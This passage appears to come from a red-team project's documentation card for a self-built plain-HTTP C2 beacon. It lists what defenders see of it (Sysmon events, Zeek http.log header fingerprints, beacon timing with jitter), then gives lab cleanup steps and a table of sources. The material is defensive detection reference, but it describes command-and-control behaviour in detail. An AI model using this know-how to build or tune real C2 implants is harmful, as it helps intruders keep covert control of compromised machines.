- 主机网络事件：Sysmon 事件 ID 3（NetworkConnect，默认禁用，需按目标端口或映像选择性开启）记录 `Image`、`ProcessGuid`、`Protocol`、`SourceIp`、`DestinationIp`、`DestinationPort`，表现为同一进程按 `<BEACON_INTERVAL>` ± `<JITTER>` 周期连接 `<C2_HOST>:<C2_PORT>`，连接失败时呈 1s/2s/4s 密集重试；事件 ID 22（DnsQuery）在 `<C2_HOST>` 为域名时记录 `QueryName`、`QueryResults`、`Image`、`ProcessId`，DNS 缓存过期或 TTL 到期时出现。辅以事件 ID 1（ProcessCreate，命令行与哈希）与事件 ID 7（ImageLoad，加载 `ws2_32.dll`）；本卡不写盘，事件 ID 11（FileCreate）仅在用户自行放置配置或重定向日志时出现。字段说明见 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)。
- ETW 内核网络：`Microsoft-Windows-Kernel-Network` provider 的 TCP 连接与数据流事件可按进程与目的地址关联，观测到 `<C2_HOST>:<C2_PORT>` 的周期 TCP 建连与短事务收发；具体事件 ID 与字段名随 Windows 版本变化，本机未抓取，**精确事件号与字段写卡时回填**。
- 代理与 Zeek `http.log`：本卡为明文 HTTP/1.1，Zeek `http.log` 或 HTTP 代理日志可见固定 `user_agent` 为 `<USER_AGENT>`、固定请求头顺序（`Host`、`User-Agent`、`Accept: */*`、`Connection: keep-alive`，POST 追加 `Content-Type`、`Content-Length`），缺少 `Accept-Encoding`、`Accept-Language`、`Referer`、`Cookie` 等常见浏览器头；`method` 为 `GET <URI_GET>` 按周期出现，收到 `200` 后同连接跟随一次 `POST <URI_POST>`；`status_code` 常见 `204`/`304`/`200`。`conn.log` 可对照周期连接时长与字节数，`dns.log` 对照域名解析节奏。
- 服务端与日志侧：自建 HTTP 服务访问日志按 `<BEACON_INTERVAL>` ± `<JITTER>` 出现 GET，任务探测 POST 仅在 `200` 后出现；异常时集中出现 `401`/`403`、连接重置或 1s/2s/4s 重连簇。程序 stderr 的 `event`、`rc`、`err` 可串联同一轮连接，但不含头原文与载荷。
- ATT&CK 对照：T1071.001（Application Layer Protocol: Web Protocols，命令与控制战术，<https://attack.mitre.org/techniques/T1071/001/>）。库内可衔接资料：[C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)（§2.2 HTTP(S)/Malleable profile、§2.3 TLS 指纹；本卡为明文 HTTP，不涉及 TLS 指纹）、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)（出站路径、停用与清理）、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)。库内专门的 ATT&CK 技术映射条目与 ETW provider 具体事件字段：**写卡时回填**。

## 清理与回滚

- 停止程序：前台运行时按 Ctrl+C/Ctrl+Break（≤200ms 内退出 0 并写 `beacon.stop`）；必要时在隔离靶场用 `taskkill /IM 原始HTTP11_beacon.exe /F` 结束自建进程，再用 `tasklist | findstr 原始HTTP11_beacon` 确认无残留。进程退出时 `SocketGuard` 已 `closesocket`，`WsaGuard` 已 `WSACleanup`，不留系统级状态。
- 删除编译产物与临时文件：`原始HTTP11_beacon.exe`、`原始HTTP11_beacon.obj`、重定向的日志（如 `beacon.jsonl`）、为测试临时创建的 `cskf.json`；确认仓库与工作目录中没有这些文件。
- 清理环境变量：当前会话若设置过 `CSKF_*`，用 Bash `unset CSKF_C2_HOST CSKF_C2_PORT ...` 或 PowerShell `Remove-Item Env:CSKF_C2_HOST` 清除；程序不读写凭据、不写注册表、不安装服务或计划任务。
- 关闭自建 HTTP 服务：停止隔离靶场的本地明文 HTTP 服务，确认 `<C2_PORT>` 不再监听，清空测试请求记录；如修改过防火墙出站规则或系统代理，恢复原配置。
- 复验：对 `<C2_HOST>:<C2_PORT>` 发起连接应被拒绝；工作目录只剩源码与库内文档；普通新会话中不存在 `CSKF_*` 变量；`git status` 无新增二进制或凭据文件。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符、四层配置注入、日志字段、退出码与短码。
- [协议与帧格式约定](../协议与帧格式约定.md)（R-C2X-D03）：信封字段、`enc` 编码、HTTP 体边界与 R-C2X-52 对齐要求（§8.3）。
- [自研 HTTP(S) C2 服务端 API 契约](../server/API契约.md)（R-C2X-D04）：`/register`、`/poll`、`/result` 的请求响应、鉴权与状态码。
- [HTTP 轮询（WinHTTP）](../beacon/HTTP轮询WinHTTP.md)（R-C2X-01）：WinHTTP 对照实现与检测观测写法。
- [控制通道与远程任务代码卡 README](../README.md)：目录导航与 R-C2X-52 的用途说明。
- [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)：检测观测衔接资料。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-52 清单行与完成标准。

### 官方文档与标准（取得日期 2026-12-22）

| 来源 | 标题 / 发布者 | 原始地址 | 版本 | 核对内容 |
| --- | --- | --- | --- | --- |
| RFC 9112 | *HTTP/1.1*，IETF | <https://www.rfc-editor.org/rfc/rfc9112.html> | STD 99（2022-06） | §3.2 Host 与端口、§5.1 字段名、§6.1–6.3 `Transfer-Encoding`/`Content-Length` 与两者并存的拒绝、§7.1 chunked 块长与 0 块 |
| RFC 9110 | *HTTP Semantics*，IETF | <https://www.rfc-editor.org/rfc/rfc9110.html> | STD 97（2022-06） | §6.4.1、§15.3.5 `204` 无内容、`304` 未修改；§15.5 状态码语义 |
| RFC 8259 | *The JavaScript Object Notation (JSON) Data Interchange Format*，IETF | <https://www.rfc-editor.org/rfc/rfc8259.html> | STD 90（2017-12） | UTF-8 无 BOM、控制字符转义、对象键与数字语法 |
| RFC 9293 | *Transmission Control Protocol (TCP)*，IETF | <https://www.rfc-editor.org/rfc/rfc9293.html> | STD 7（2022-08） | TCP 字节流语义、粘包与半包、连接建立与关闭 |
| Microsoft Learn | *WSAStartup*、*getaddrinfo*、*connect*、*select (Winsock)*、*getsockopt(SO_ERROR)*、*setsockopt(SO_RCVTIMEO/SO_SNDTIMEO)*、*ioctlsocket(FIONBIO)*，Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/winsock2/>、<https://learn.microsoft.com/en-us/windows/win32/api/ws2tcpip/> | Windows SDK 10.0.22621 / Winsock 2.2 | 2.2 版协商、IPv4 地址解析、非阻塞 connect 与 `WSAEWOULDBLOCK`、超时选项单位（DWORD 毫秒） |
| Microsoft Learn | *Sysmon Events* / *Sysmon*，Microsoft | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events>、<https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | 当前发布版（2026-12-22 查阅） | 事件 ID 3（NetworkConnect，默认禁用）、22（DnsQuery）、1、7、11 的字段与配置 |
| Microsoft Learn | *ETW Microsoft-Windows-Kernel-Network*，Microsoft | <https://learn.microsoft.com/en-us/windows/win32/etw/about-event-tracing> | Windows 10/11 x64 | ETW provider 采集机制；精确事件号与字段未实测，写卡时回填 |
| MITRE ATT&CK | *T1071.001 Application Layer Protocol: Web Protocols*，The MITRE Corporation | <https://attack.mitre.org/techniques/T1071/001/> | 2026-12-22 查阅 | 命令与控制战术下 Web 协议通道的技术编号与定义 |

### 许可

本卡源码与文字为项目原创内容，采用 MIT 许可（项目补写），编写日期 2026-12-22。RFC 文档归 IETF、Win32 与 Sysmon 文档归 Microsoft、ATT&CK 归 The MITRE Corporation，仅作出处标注，未复制其正文。示例中的 `sid`、`tid`、IP、时间、UA 与探测体均为虚构测试值；文中不含真实 C2 地址、令牌、凭据与密钥。

取得日期：2026-12-22。
